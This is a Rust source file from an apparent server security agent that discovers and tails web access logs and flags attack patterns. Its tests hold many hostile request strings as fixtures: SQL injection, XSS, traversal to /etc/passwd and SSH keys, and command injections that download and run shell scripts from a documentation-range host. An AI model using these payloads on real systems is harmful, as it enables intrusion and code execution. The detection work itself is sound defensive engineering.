pub fn parse_sites(conf: &str) -> Vec<(String, String)> {
    fn flush(roots: &mut Vec<String>, names: &mut Vec<String>, out: &mut Vec<(String, String)>) {
        let n = names.join(", ");
        out.extend(roots.drain(..).map(|r| (r, n.clone())));
        names.clear();
    }
    let (mut out, mut roots, mut names) = (Vec::new(), Vec::new(), Vec::new());
    for l in conf.lines() {
        let l = l.trim();
        if l.starts_with('#') {
            continue;
        }
        if l.starts_with("server {") || l == "server{" || l.starts_with("<VirtualHost") {
            flush(&mut roots, &mut names, &mut out);
            continue;
        }
        let clean = |v: &str| v.trim().trim_end_matches(';').trim().trim_matches('"').trim_matches('\'').trim_end_matches('/').to_string();
        if let Some(v) = l.strip_prefix("root ").or_else(|| l.strip_prefix("DocumentRoot ")) {
            let v = clean(v);
            if v.starts_with('/') && !v.contains('$') && !v.contains('%') {
                roots.push(v);
            }
        } else if let Some(v) = l.strip_prefix("server_name ").or_else(|| l.strip_prefix("ServerName ")).or_else(|| l.strip_prefix("ServerAlias ")) {
            for n in clean(v).split_whitespace() {
                let n = n.trim_matches('"').split(':').next().unwrap_or("");
                if n.contains('.') && !n.contains('$') && !names.iter().any(|x| x == n) && names.len() < 4 {
                    names.push(n.to_string());
                }
            }
        }
    }
    flush(&mut roots, &mut names, &mut out);
    out
}

/// Find access logs: default paths of the distributions and common panels.
pub fn discover() -> Vec<String> {
    let mut out = Vec::new();
    let mut add_dir = |dir: &str, pred: &dyn Fn(&str) -> bool| {
        if let Ok(rd) = std::fs::read_dir(dir) {
            for e in rd.flatten() {
                let n = e.file_name().to_string_lossy().to_string();
                if pred(&n) && e.file_type().map(|t| t.is_file()).unwrap_or(false) {
                    out.push(format!("{dir}/{n}"));
                }
            }
        }
    };
    let access = |n: &str| n.contains("access") && (n.ends_with(".log") || n.ends_with("access_log") || n.ends_with("_log"));
    add_dir("/var/log/nginx", &access);
    add_dir("/var/log/apache2", &access);
    add_dir("/var/log/httpd", &access);
    // Plesk: /var/www/vhosts/system/<domain>/logs/access_log, access_ssl_log
    if let Ok(rd) = std::fs::read_dir("/var/www/vhosts/system") {
        for d in rd.flatten() {
            let dir = format!("/var/www/vhosts/system/{}/logs", d.file_name().to_string_lossy());
            add_dir(&dir, &|n: &str| n == "access_log" || n == "access_ssl_log" || n == "proxy_access_log" || n == "proxy_access_ssl_log");
        }
    }
    // ISPConfig: /var/log/ispconfig/httpd/<domain>/access.log
    if let Ok(rd) = std::fs::read_dir("/var/log/ispconfig/httpd") {
        for d in rd.flatten() {
            add_dir(&format!("/var/log/ispconfig/httpd/{}", d.file_name().to_string_lossy()), &|n: &str| n == "access.log");
        }
    }
    out.sort();
    out.dedup();
    out.truncate(200);
    out
}

/// At most this many access logs are read (manual, standard locations and running web servers together)
pub const MAX_LOGS: usize = 200;

/// Keep a log file once (the same file under two paths – symlinked panel folders, the path a server holds open – is
/// read only once); returns the path kept for this file
fn keep(p: &str, out: &mut Vec<String>, ids: &mut HashMap<(u64, u64), String>) -> Option<String> {
    use std::os::unix::fs::MetadataExt;
    let m = std::fs::metadata(p).ok().filter(|m| m.is_file())?;
    let id = (m.dev(), m.ino());
    if let Some(k) = ids.get(&id) {
        return Some(k.clone());
    }
    if out.len() >= MAX_LOGS {
        return None;
    }
    ids.insert(id, p.to_string());
    out.push(p.to_string());
    Some(p.to_string())
}

/// All access logs to read (0.9.14): logs added by the admin (`tyrosecd weblog add`) first, then the standard
/// locations, then the access logs of running web servers (open files and configuration, `servers::scan`). Only
/// existing regular files, each file once, at most `MAX_LOGS`. Returns the logs and the servers with their logs
/// renamed to the path kept.
pub fn discover_all(manual: &[String], found: &servers::Found) -> (Vec<String>, Vec<servers::Server>) {
    discover_from(manual, &discover(), found)
}

fn discover_from(manual: &[String], standard: &[String], found: &servers::Found) -> (Vec<String>, Vec<servers::Server>) {
    let (mut out, mut ids) = (Vec::new(), HashMap::new());
    for p in manual.iter().chain(standard.iter()) {
        keep(p, &mut out, &mut ids);
    }
    let mut srv = found.servers.clone();
    for s in srv.iter_mut() {
        let mut logs: Vec<String> = s.logs.iter().filter_map(|l| keep(l, &mut out, &mut ids)).collect();
        logs.dedup();
        s.logs = logs;
    }
    (out, srv)
}

/// What the agent reads (inventory `web`, 0.9.14): web servers seen, number of access logs read, manually added logs
#[derive(Clone, Debug, Default, PartialEq)]
pub struct WebStatus {
    pub servers: Vec<ServerStatus>,
    /// access logs read (all sources)
    pub logs: usize,
    /// logs added with `tyrosecd weblog add` (also those that do not exist yet)
    pub manual: usize,
}

#[derive(Clone, Debug, Default, PartialEq)]
pub struct ServerStatus {
    pub name: String,
    pub exe: String,
    /// access logs of this server that are read
    pub logs: usize,
    /// the server hands (some) access logs to a program or syslog
    pub piped: bool,
}

static STATUS: Mutex<Option<WebStatus>> = Mutex::new(None);

fn status_of(srv: &[servers::Server], read: impl Fn(&str) -> bool, logs: usize, manual: usize) -> WebStatus {
    WebStatus {
        servers: srv.iter().map(|s| ServerStatus { name: s.name.clone(), exe: s.exe.clone(), logs: s.logs.iter().filter(|l| read(l)).count(), piped: s.piped }).collect(),
        logs,
        manual,
    }
}

/// Current state for the inventory: from the running log analysis, otherwise (`tyrosecd inventory` without the agent)
/// what a discovery finds now
pub fn web_status() -> WebStatus {
    if let Some(s) = STATUS.lock().unwrap_or_else(|e| e.into_inner()).clone() {
        return s;
    }
    let (logs, srv) = discover_all(&[], &servers::cached());
    let ok: Vec<&String> = logs.iter().filter(|p| open_log(p).is_some()).collect();
    status_of(&srv, |l| ok.iter().any(|p| *p == l), ok.len(), 0)
}

/// Check a log path given by the admin (`tyrosecd weblog add`): absolute, an existing regular file that opens under
/// the same rules as every log (no FIFO/device, no symlink in a folder others can write). Returns how many of its
/// last lines are in a format the agent reads (combined/common) and how many lines were looked at.
pub fn probe_log(path: &str) -> Result<(usize, usize), String> {
    if !path.starts_with('/') || path.chars().any(|c| c.is_control()) {
        return Err("give the absolute path of the access log file".into());
    }
    if ["/proc/", "/sys/", "/dev/"].iter().any(|p| path.starts_with(p)) {
        return Err("not a log file".into());
    }
    let mut f = open_log(path).ok_or("not an existing regular file that can be opened safely (FIFOs, devices and symlinks in folders writable by others are refused)")?;
    let len = f.metadata().map(|m| m.len()).unwrap_or(0);
    f.seek(SeekFrom::Start(len.saturating_sub(64 * 1024))).map_err(|e| e.to_string())?;
    let mut buf = Vec::new();
    f.take(64 * 1024).read_to_end(&mut buf).map_err(|e| e.to_string())?;
    let text = String::from_utf8_lossy(&buf);
    // the last 20 complete lines (the first one read may be cut off)
    let last: Vec<&str> = text.lines().filter(|l| !l.trim().is_empty()).rev().take(20).collect();
    Ok((last.iter().filter(|l| parse_line(l).is_some()).count(), last.len()))
}

/// A monitored log file (follows log rotation via inode change and truncation).
struct Tail {
    path: String,
    file: std::fs::File,
    ino: u64,
    pending: Vec<u8>,
    /// the path did not exist on the last read without new data – look for logs again
    gone: bool,
}

/// Open a log file safely: regular files only (no FIFOs/devices – a FIFO would make the analysis hang), non-
/// blocking; if the file is in a directory writable by others than root (e.g. per-website logs or a
/// log directory owned by the web server user), a symlink as the last path component is not followed – otherwise
/// that user could replace `access.log` with a link to a root file. Symlinks created by the admin in
/// root-owned directories remain allowed.
fn open_log(path: &str) -> Option<std::fs::File> {
    use std::os::unix::fs::{MetadataExt, OpenOptionsExt};
    let dir = std::path::Path::new(path).parent()?;
    let dm = std::fs::metadata(dir).ok()?;
    let untrusted = dm.uid() != 0 || dm.mode() & 0o022 != 0;
    let mut flags = libc::O_NONBLOCK;
    if untrusted {
        flags |= libc::O_NOFOLLOW;
    }
    let file = std::fs::OpenOptions::new().read(true).custom_flags(flags).open(path).ok()?;
    file.metadata().ok().filter(|m| m.is_file())?;
    Some(file)
}

impl Tail {
    fn open(path: &str) -> Option<Tail> {
        use std::os::unix::fs::MetadataExt;
        let mut file = open_log(path)?;
        file.seek(SeekFrom::End(0)).ok()?;
        let ino = file.metadata().ok()?.ino();
        Some(Tail { path: path.to_string(), file, ino, pending: Vec::new(), gone: false })
    }

    /// New complete lines (at most 4 MB per call, so that one file does not block everything)
    fn lines(&mut self) -> Vec<String> {
        use std::os::unix::fs::MetadataExt;
        let mut buf = vec![0u8; 64 * 1024];
        let mut total = 0;
        while total < 4 << 20 {
            match self.file.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    self.pending.extend_from_slice(&buf[..n]);
                    total += n;
                }
            }
        }
        if total == 0 {
            match std::fs::metadata(&self.path) {
                Ok(m) => {
                    self.gone = false;
                    if m.ino() != self.ino || m.len() < self.file.stream_position().unwrap_or(0) {
                        if let Some(nf) = open_log(&self.path) {
                            self.file = nf; // rotated: new file from the start
                            self.ino = m.ino();
                            self.pending.clear();
                        }
                    }
                }
                Err(_) => self.gone = true,
            }
        }
        let mut out = Vec::new();
        while let Some(i) = self.pending.iter().position(|&b| b == b'\n') {
            let line: Vec<u8> = self.pending.drain(..=i).collect();
            if line.len() <= 16 * 1024 {
                out.push(String::from_utf8_lossy(&line).trim_end().to_string());
            }
        }
        if self.pending.len() > 64 * 1024 {
            self.pending.clear(); // discard an overlong line without a line break
        }
        out
    }
}

/// Look for logs again at the latest after this time (new websites, servers started or moved)
const REDISCOVER: Duration = Duration::from_secs(300);
/// … and earlier (at most this often) when a log disappeared or the manually added logs changed
const REDISCOVER_MIN: Duration = Duration::from_secs(30);

/// Analyze logs until `stop`; `manual` returns the logs added by the admin (agent configuration, asked again every
/// 30 s); `emit` receives findings and login events.
pub fn run(stop: Arc<AtomicBool>, recent: Arc<RecentPhp>, manual: impl Fn() -> Vec<String>, emit: impl Fn(Out)) {
    let mut az = Analyzer::new(recent);
    let mut tails: HashMap<String, Tail> = HashMap::new();
    let mut last_discover = Instant::now() - Duration::from_secs(3600);
    let mut last_check = Instant::now();
    let mut extra = manual();
    while !stop.load(Ordering::Relaxed) {
        let mut due = last_discover.elapsed() >= REDISCOVER;
        if last_check.elapsed() >= REDISCOVER_MIN {
            last_check = Instant::now();
            let m = manual();
            if m != extra {
                extra = m;
                due = true;
            }
            due |= last_discover.elapsed() >= REDISCOVER_MIN && tails.values().any(|t| t.gone);
        }
        if due {
            az.set_sites(docroots());
            let (found, srv) = discover_all(&extra, &servers::cached());
            tails.retain(|p, _| found.contains(p));
            for p in &found {
                if !tails.contains_key(p) {
                    if let Some(t) = Tail::open(p) {
                        tails.insert(p.clone(), t);
                    }
                }
            }
            let st = status_of(&srv, |l| tails.contains_key(l), tails.len(), extra.len());
            *STATUS.lock().unwrap_or_else(|e| e.into_inner()) = Some(st);
            last_discover = Instant::now();
        }
        let mut busy = false;
        for (path, t) in tails.iter_mut() {
            let log = path.rsplit('/').take(2).collect::<Vec<_>>().into_iter().rev().collect::<Vec<_>>().join("/");
            for line in t.lines() {
                busy = true;
                // 0.9.12: a line is untrusted input – a panic while parsing or analysing it skips only this line
                let out = tyrosd_core::guard::isolated("access-log line", || {
                    let r = parse_line(&line)?;
                    // share of the requests per address (proxy protection before IP blocks)
                    let attack = attack_pattern(&r);
                    share::note(&r, r.status >= 400 || attack.is_some());
                    Some(az.feed_checked(&r, &log, attack))
                });
                for o in out.flatten().into_iter().flatten() {
                    emit(o);
                }
            }
        }
        for o in az.flush(false) {
            emit(o);
        }
        if !busy {
            std::thread::sleep(Duration::from_millis(1000));
        }
    }
    for o in az.flush(true) {
        emit(o);
    }
}

#[cfg(test)]
mod tests {

    #[test]
    fn decoy_secret_url_and_file_fetch() {
        set_decoys(vec![DecoyWeb { id: 7, url_path: "/admin-backup-7f3a9c/".into(), file_name: ".env.backup".into() }]);
        let mut az = Analyzer::new(std::sync::Arc::new(RecentPhp::default()));
        let req = |path: &str| Req { vhost: "shop.example".into(), ip: "203.0.113.9".into(), method: "GET".into(), path: path.into(), query: String::new(), status: 404, size: 10, ua: String::new() };
        let out = az.feed(&req("/admin-backup-7f3a9c/login"), "nginx/access.log");
        assert!(matches!(&out[..], [Out::Detect(d)] if d.rule == "decoy_url" && d.severity == "critical" && d.key == "decoy:7"));
        let out = az.feed(&req("/.env.backup"), "nginx/access.log");
        assert!(matches!(&out[..], [Out::Detect(d)] if d.rule == "decoy_fetched"));
        // similar but different path: no hit
        assert!(decoy_hit("/admin-backup-7f3a9").is_none());
        set_decoys(Vec::new());
    }

    use super::*;

    const COMBINED: &str = r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /wp-content/uploads/2026/11/x.php?cmd=id HTTP/1.1" 200 512 "-" "curl/8.0""#;

    #[test]
    fn parses_formats() {
        let r = parse_line(COMBINED).unwrap();
        assert_eq!((r.ip.as_str(), r.method.as_str(), r.path.as_str(), r.query.as_str(), r.status, r.size), ("203.0.113.9", "GET", "/wp-content/uploads/2026/11/x.php", "cmd=id", 200, 512));
        assert_eq!(r.ua, "curl/8.0");
        let v = parse_line(r#"shop.example:443 2001:db8::7 - - [15/Nov/2026:10:00:00 +0100] "POST /wp-login.php HTTP/2.0" 302 0 "https://shop.example/wp-login.php" "Mozilla""#).unwrap();
        assert_eq!((v.vhost.as_str(), v.ip.as_str(), v.status), ("shop.example", "2001:db8::7", 302));
        let c = parse_line(r#"198.51.100.1 - - [15/Nov/2026:10:00:00 +0100] "GET /a%20b.php HTTP/1.0" 404 -"#).unwrap();
        assert_eq!((c.path.as_str(), c.size), ("/a b.php", 0));
        assert!(parse_line("broken").is_none());
        assert!(parse_line(r#"1.2.3.4 - - [x] "\x16\x03\x01" 400 0 "-" "-""#).is_none()); // TLS on an HTTP port
    }

    #[test]
    fn probes_become_statistics_not_alerts() {
        let root = std::env::temp_dir().join(format!("wp-{}", std::process::id()));
        std::fs::create_dir_all(&root).unwrap();
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.set_sites(vec![(root.to_string_lossy().into_owned(), String::new())]);
        for p in ["/.env", "/phpmyadmin/index.php", "/does-not-exist.php", "/.git/config"] {
            let st = if p == "/.env" { 200 } else { 404 };
            let r = parse_line(&format!(r#"91.92.93.20 - - [15/Nov/2026:10:00:00 +0100] "GET {p} HTTP/1.1" {st} 900 "-" "x""#)).unwrap();
            assert!(a.feed(&r, "l").is_empty(), "{p}");
        }
        let ok = parse_line(r#"91.92.93.20 - - [15/Nov/2026:10:00:00 +0100] "GET /index.php HTTP/1.1" 200 900 "-" "x""#).unwrap();
        assert!(a.feed(&ok, "l").is_empty());
        let out = a.flush(true);
        let Some(Out::Detect(d)) = out.first() else { panic!("no statistics") };
        assert_eq!((d.rule.as_str(), d.severity.as_str()), ("web_probes", "info"));
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        assert_eq!((v["total"].as_u64(), v["ips"][0]["ip"].as_str(), v["ips"][0]["n"].as_u64()), (Some(4), Some("91.92.93.20"), Some(4)));
        assert!(a.flush(true).is_empty()); // reset
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn attack_patterns_in_request_line_and_user_agent() {
        let req = |target: &str, ua: &str| parse_line(&format!(r#"203.0.113.5 - - [05/Dec/2026:10:00:00 +0100] "GET {target} HTTP/1.1" 404 10 "-" "{ua}""#)).unwrap();
        for (t, k) in [
            ("/?id=1%20UNION%20ALL%20SELECT%20NULL,version()--", "sqli"),
            ("/?q=1'%20or%20'1'='1", "sqli"),
            ("/item?id=1%20AND%20SLEEP(5)", "sqli"),
            ("/?s=x%20from%20information_schema.tables", "sqli"),
            ("/?q=%3Cscript%3Ealert(1)%3C/script%3E", "xss"),
            ("/?q=%253Cscript%253Ealert(1)", "xss"),
            ("/?x=%3Cimg%20src=x%20onerror=prompt(1)%3E", "xss"),
            ("/?u=javascript:prompt(1)", "xss"),
            ("/index.php?file=../../../../etc/passwd", "traversal"),
            ("/?f=..%2f..%2fetc%2fshadow", "traversal"),
            ("/?page=php://filter/convert.base64-encode/resource=index", "traversal"),
            ("/?cmd=;cat%20/etc/hosts", "traversal"),
            ("/?host=127.0.0.1;id", "command"),
            ("/?x=$(whoami)", "command"),
            ("/cgi-bin/x?a=/bin/bash%20-c", "command"),
            ("/?c=system('id')", "code"),
            ("/?x=%3C?php%20phpinfo();", "code"),
        ] {
            assert_eq!(attack_pattern(&req(t, "Mozilla/5.0")), Some(k), "{t}");
        }
        assert_eq!(attack_pattern(&req("/", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)")), Some("tool"));
        assert_eq!(attack_pattern(&req("/", "sqlmap/1.8#stable (https://sqlmap.org)")), Some("tool"));
        // ordinary requests of websites and shops
        for t in [
            "/", "/wp-login.php", "/?s=union+station+select+menu", "/blog/how-to-select-a-union", "/?p=123&preview=true",
            "/shop/category?order=price&dir=asc", "/wp-json/wp/v2/posts?_embed", "/?utm_source=newsletter&utm_campaign=x",
            "/search?q=system+requirements", "/?q=evaluation+report", "/catalog/cats-and-dogs", "/en/identity/", "/assets/app.js?v=1.2.3",
            "/?redirect_to=https%3A%2F%2Fexample.com%2Fwp-admin%2F", "/?q=rock+%26+roll", "/?q=O'Reilly+books",
            // live logs 05.12.2026: shortened links of crawlers, broken data URI
            "/en/usa/boston/restaurants/x/www.yellowpages.com/hyde-park.../little-haiti", "/de/x/www.rent.com/.../denham-springs",
            "/data:image/svg+xml,%3Csvg%20xmlns='http://www.w3.org/2000/svg'%20viewBox='0%200%2064%2064'%3E",
        ] {
            assert_eq!(attack_pattern(&req(t, "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")), None, "{t}");
        }
    }

    /// CRS v4.31.0 tests recognised by 0.9.12 in the purple run of 07.12.2026 (access log of the test server)
    const CRS_DETECTED: &[(&str, &str, &str)] = &[
        ("crs-913100-1", "tool", r##"203.0.113.50 - - [07/Dec/2026:08:51:24 +0000] "GET /get HTTP/1.1" 404 451 "-" "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 5.1; SV1; .NET CLR 2.0.50727) Havij""##),
        ("crs-913100-2", "tool", r##"203.0.113.50 - - [07/Dec/2026:08:52:25 +0000] "GET /get HTTP/1.1" 404 451 "-" "Arachni/0.2.1""##),
        ("crs-913100-4", "tool", r##"203.0.113.50 - - [07/Dec/2026:08:53:33 +0000] "GET /get HTTP/1.1" 404 451 "-" "nessus""##),
        ("crs-930110-2", "traversal", r##"203.0.113.50 - - [07/Dec/2026:08:55:57 +0000] "GET /get?arg=../../../etc/passwd HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-930120-1", "traversal", r##"203.0.113.50 - - [07/Dec/2026:08:57:04 +0000] "GET /get/index.php?file=News&op=../../../../../boot.ini%00 HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-932160-1", "traversal", r##"203.0.113.50 - - [07/Dec/2026:08:58:31 +0000] "GET /get?932160-1=cat%20/etc/passwd HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-941100-1", "xss", r##"203.0.113.50 - - [07/Dec/2026:09:00:29 +0000] "GET /get/demo/xss/xml/vuln.xml.php?input=<script+xmlns=\"http://www.w3.org/1999/xhtml\">setTimeout(\"top.frame2.location=\"javascript:(function+()+{var+x+=+document.createElement(\\\\\"script\\\\\");x.src+=+\\\\\"//sdl.me/popup.js?//\\\\\";document.childNodes\\\\[0\\\\].appendChild(x);}());\"\",1000)</script>&// HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-941100-2", "xss", r##"203.0.113.50 - - [07/Dec/2026:09:01:36 +0000] "GET /get/char_test?mime=text/xml&body=%3Cx:script%20xmlns:x=%22http://www.w3.org/1999/xhtml%22%20src=%22data:,alert(1)%22%20/%3E HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-941110-2", "xss", r##"203.0.113.50 - - [07/Dec/2026:09:03:10 +0000] "GET /get?x=<script+>alert(1);</script> HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-941160-1", "xss", r##"203.0.113.50 - - [07/Dec/2026:09:04:18 +0000] "GET /get/demo/xss/xml/vuln.xml.php?input=<script+xmlns=\"http://www.w3.org/1999/xhtml\">setTimeout(\"top.frame2.location=\"javascript:(function+()+{var+x+=+document.createElement(\\\\\"script\\\\\");x.src+=+\\\\\"//sdl.me/popup.js?//\\\\\";document.childNodes\\\\[0\\\\].appendChild(x);}());\"\",1000)</script>&// HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-941160-2", "xss", r##"203.0.113.50 - - [07/Dec/2026:09:05:26 +0000] "GET /get/char_test?mime=text/xml&body=%3Cx:script%20xmlns:x=%22http://www.w3.org/1999/xhtml%22%20src=%22data:,alert(1)%22%20/%3E HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
    ];
    /// CRS tests with the payload visible in the query that 0.9.12 missed (0.9.13: O-1, O-2, O-3)
    const CRS_NEW: &[(&str, &str, &str)] = &[
        ("crs-930100-2", "traversal", r##"203.0.113.50 - - [07/Dec/2026:08:55:06 +0000] "GET /get?foo=.../.../WINDOWS/win.ini HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-930120-4", "traversal", r##"203.0.113.50 - - [07/Dec/2026:08:58:06 +0000] "GET /get?foo=arg&path_comp=.ssh/id_rsa HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-942140-1", "sqli", r##"203.0.113.50 - - [07/Dec/2026:09:07:24 +0000] "GET /get?sql_table=pg_catalog HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
    ];
    /// header/cookie/body tests: the access log only shows the bare request - must stay without a hit (no test gaming)
    const CRS_INVISIBLE: &[&str] = &[
        r##"203.0.113.50 - - [07/Dec/2026:08:54:40 +0000] "GET /get HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##,
        r##"203.0.113.50 - - [07/Dec/2026:09:06:34 +0000] "POST /post HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##,
    ];

    fn line(target: &str, status: u16) -> Req {
        parse_line(&format!(r#"203.0.113.5 - - [07/Dec/2026:10:00:00 +0100] "GET {target} HTTP/1.1" {status} 10 "-" "Mozilla/5.0""#)).unwrap()
    }

    /// 0.9.13 regression guard: every CRS test that 0.9.12 recognised gives the same kind; the three visible ones that
    /// were missed are recognised now; header/body tests stay invisible
    #[test]
    fn crs_websatz_still_detected_and_new() {
        for (id, kind, l) in CRS_DETECTED {
            let r = parse_line(l).unwrap_or_else(|| panic!("{id}: not parsed"));
            assert_eq!(attack_pattern_0912(&r), Some(*kind), "{id}: 0.9.12 reference");
            assert_eq!(attack_pattern(&r), Some(*kind), "{id}");
        }
        for (id, kind, l) in CRS_NEW {
            let r = parse_line(l).unwrap();
            assert_eq!(attack_pattern_0912(&r), None, "{id}: missed by 0.9.12");
            assert_eq!(attack_pattern(&r), Some(*kind), "{id}");
        }
        for l in CRS_INVISIBLE {
            assert_eq!(attack_pattern(&parse_line(l).unwrap()), None, "{l}");
        }
    }

    /// real attacks seen in the fleet (addresses replaced by documentation addresses) – recognised by 0.9.12 and 0.9.13
    #[test]
    fn fleet_attacks_stay_detected() {
        for (t, k) in [
            ("/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://203.0.113.7:8088/Mozi.m+-O+/tmp/netgear;sh+netgear&curpath=/&currentsetting.htm=1", "command"),
            ("/shell?cd+/tmp;rm+-rf+*;wget+http://203.0.113.7/jaws;sh+/tmp/jaws", "command"),
            ("/?x=;cd${IFS}/tmp;wget${IFS}http://203.0.113.7/a.sh;sh${IFS}a.sh", "command"),
            ("/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(id>`wget+-O-+http://203.0.113.7/t|sh`)", "command"),
            ("/x$(echo${IFS}a)|/apps/index.php", "command"),
            ("/wp-admin/admin-ajax.php?action=fetch_posts&id[where]=1)+AND+(SELECT+1+FROM+(SELECT(SLEEP(5)))x)--+-", "sqli"),
            ("/ping.cgi?pingIpAddress=google.fr;wget%20http://203.0.113.7/x.sh%20-O%20/tmp/x.sh", "command"),
            // CGI reading the raw query: `&` before a command is still a command
            ("/cgi-bin/diag.cgi?1.1.1.1&wget+http://203.0.113.7/x", "command"),
            ("/cgi-bin/diag.cgi?ip=1.1.1.1&&id", "command"),
            // `&` encoded inside a value
            ("/?host=127.0.0.1%26cat%20x", "command"),
        ] {
            let r = line(t, 404);
            assert_eq!(attack_pattern_0912(&r), Some(k), "0.9.12 reference: {t}");
            assert_eq!(attack_pattern(&r), Some(k), "{t}");
        }
        // only 0.9.13: `${IFS}` alone, `+` as blank (form encoding)
        for (t, k) in [
            ("/cgi-bin/x.cgi?cmd=wget${IFS}http://203.0.113.7/a", "command"),
            ("/?q=1'+or+'1'='1", "sqli"),
            ("/?host=127.0.0.1;+id", "command"),
            ("/?host=127.0.0.1+%26%26+id", "command"),
        ] {
            assert_eq!(attack_pattern(&line(t, 404)), Some(k), "{t}");
        }
    }

    /// live false positives (07.12.2026) and ordinary shop/CMS URLs: parameter separators are no command chaining
    #[test]
    fn parameters_are_no_command_chaining() {
        for t in [
            "/api/automationen/board?pipeline=beratung&ids%5B%5D=4824&ids%5B%5D=3282&ids%5B%5D=4678&ids%5B%5D=4592",
            "/api/automationen/board?pipeline=beratung&id=4824&ls=1&cat=3&sh=2&echo=1",
            "/index.php?option=com_content&view=article&id=5",
            "/index.php?option=com_content&id=5&view=article&catid=2",
            "/shop/?add-to-cart=123&quantity=1",
            "/?wc-ajax=get_refreshed_fragments",
            "/shop/?orderby=price&paged=2",
            "/product-category/toys/?orderby=popularity&id=12&cat=4",
            "/listing?order=name-asc&p=2&id=7",
            "/widgets/cms/navigation/abc?order=topseller&p=2&properties=a|b",
            "/?s=dogs+%26+cat&post_type=product",
            "/?s=rock+%26+roll+%26+cat+stevens",
            "/?a=1&id[]=4&id[]=5",
            "/?x=1&id.x=12&id.y=7",
            "/?s=how+to+protect+id_rsa+keys",
            "/?s=.ssh+folder+permissions",
            "/?q=pg_catalog_docs",
            "/blog/hyde-park.../little-haiti?ref=a",
            "/?s=wait...+what",
        ] {
            assert_eq!(attack_pattern(&line(t, 200)), None, "{t}");
        }
        // what 0.9.12 got wrong here
        assert_eq!(attack_pattern_0912(&line("/index.php?option=com_content&view=article&id=5", 200)), Some("command"));
        assert_eq!(attack_pattern_0912(&line("/api/automationen/board?pipeline=beratung&id=4824&ls=1&cat=3&sh=2&echo=1", 200)), Some("command"));
    }

    /// database tools: system catalogs in their own URLs (2xx/3xx) are no attack; the same request answered 404 (scanner) is
    #[test]
    fn catalog_names_and_db_tools() {
        for t in ["/adminer.php?pgsql=localhost&username=postgres&db=app&ns=pg_catalog", "/phpmyadmin/sql.php?db=mysql&table=user&sql_query=SELECT+*+FROM+mysql.user",
            "/phppgadmin/redirect.php?subject=schema&schema=pg_catalog"] {
            assert_eq!(attack_pattern(&line(t, 200)), None, "{t}");
            assert_eq!(attack_pattern(&line(t, 302)), None, "{t}");
            assert_eq!(attack_pattern(&line(t, 404)), Some("sqli"), "{t}");
        }
        for t in ["/?t=pg_shadow", "/?table=sqlite_master", "/?x=1+from+sys.objects", "/item?id=1;select+*+from+pg_user"] {
            assert_eq!(attack_pattern(&line(t, 200)), Some("sqli"), "{t}");
        }
        // unchanged: information_schema/union select counted on DB tool paths as before (no weakening)
        assert_eq!(attack_pattern(&line("/adminer.php?db=information_schema", 200)), Some("sqli"));
        // only in the query, never in the path (path probing stays statistics with a threshold)
        assert_eq!(attack_pattern(&line("/pg_catalog/", 404)), None);
        assert_eq!(attack_pattern(&line("/.ssh/id_rsa", 404)), None);
        assert_eq!(attack_pattern(&line("/static/win.ini", 404)), None);
    }

    #[test]
    fn home_files_and_dots_in_query_values() {
        for t in ["/?f=.ssh/id_ed25519", "/?f=/root/.ssh/authorized_keys", "/?f=~/.bash_history", "/?file=../.aws/credentials", "/?p=....//....//etc",
            "/?f=.../.../x", "/?f=c:/windows/system.ini"] {
            assert_eq!(attack_pattern(&line(t, 404)), Some("traversal"), "{t}");
        }
        for t in ["/?f=my.ssh.notes", "/?s=bash_history", "/?f=credentials.txt", "/?q=.../x"] {
            assert_eq!(attack_pattern(&line(t, 404)), None, "{t}");
        }
    }

    /// cost per call, 0.9.12 vs 0.9.13 (run: cargo test --release -p tyrosd-source-weblog -- --ignored --nocapture timing)
    #[test]
    #[ignore]
    fn timing_attack_pattern() {
        let mut reqs: Vec<Req> = CRS_DETECTED.iter().chain(CRS_NEW.iter()).map(|(_, _, l)| parse_line(l).unwrap()).collect();
        for t in ["/", "/wp-content/themes/x/style.css?ver=6.4.2", "/index.php?option=com_content&view=article&id=5&Itemid=101",
            "/shop/?orderby=price&paged=2&filter_color=red&query_type_color=or", "/?s=how+to+protect+my+server&post_type=post",
            "/api/automationen/board?pipeline=beratung&ids%5B%5D=4824&ids%5B%5D=3282&ids%5B%5D=4678&ids%5B%5D=4592", "/assets/app.js"] {
            reqs.push(line(t, 200));
        }
        let n = 20_000;
        for (name, f) in [("0.9.12", attack_pattern_0912 as fn(&Req) -> Option<&'static str>), ("0.9.13", attack_pattern)] {
            let mut hits = 0;
            let t0 = Instant::now();
            for _ in 0..n {
                for r in &reqs {
                    hits += f(r).is_some() as usize;
                }
            }
            let per = t0.elapsed().as_nanos() as f64 / (n * reqs.len()) as f64;
            println!("{name}: {per:.0} ns per request ({} requests, {hits} hits)", n * reqs.len());
        }
    }

    /// review 07.12.2026: forms 0.9.12 recognised that the per-parameter check alone lost – payload behind 64 dummy
    /// parameters, a payload split by the first `?`, a dotted program after a raw `&`
    #[test]
    fn review_0913_no_lost_hits() {
        let pad = "a&".repeat(64);
        let target = format!("/cgi-bin/x.cgi?{pad}x=;wget+http://203.0.113.7/a");
